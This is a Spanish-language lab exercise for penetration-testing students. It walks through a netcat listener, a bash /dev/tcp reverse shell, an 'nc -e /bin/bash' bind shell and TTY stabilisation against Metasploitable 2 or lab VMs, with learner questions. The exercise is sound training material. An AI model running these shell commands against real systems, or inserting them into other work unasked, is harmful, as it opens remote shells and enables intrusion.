# 🏋️ Ejercicio 01: Shells con netcat y estabilización

**Tiempo:** 55 min · **Blanco:** Metasploitable 2 o VM de laboratorio

> ⚖️ Solo tus VMs o salas autorizadas.

---

## 🎯 Objetivo

Montar reverse y bind shells sin Metasploit y estabilizarlas.

## Paso 1: Listener

En tu Kali:

```bash
nc -lvnp 4444
```

## Paso 2: Reverse shell

En el objetivo (vía una vulnerabilidad o SSH de laboratorio), ejecuta:

```bash
bash -i >& /dev/tcp/192.168.56.1/4444 0>&1
```

**Responde:**
- ¿Recibiste la shell? ¿Con qué usuario (`id`)?

## Paso 3: Prueba varios lenguajes

Si `bash` no estuviera, prueba la variante de Python o PHP (ver teoría). Usa **revshells.com** para generarlas con tu IP.

**Responde:**
- ¿Cuál funcionó en tu objetivo?

## Paso 4: Estabiliza a TTY

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

**Responde:**
- ¿Funcionan ahora `Ctrl+C`, el historial y el autocompletado?

## Paso 5: Bind shell

En el objetivo:

```bash
nc -lvnp 5555 -e /bin/bash     # si nc tiene -e
```

En tu Kali:

```bash
nc 192.168.56.X 5555
```

**Responde:**
- ¿Cuándo usarías bind en vez de reverse?

---

## ✅ Al terminar

- [ ] Monté una reverse shell con netcat
- [ ] La estabilicé a una TTY interactiva
- [ ] Probé una bind shell y sé cuándo usar cada una

[← Teoría](../1-teoria/04-web-a-rce.md) · [Siguiente: Adaptar exploit →](02-adaptar-exploit.md)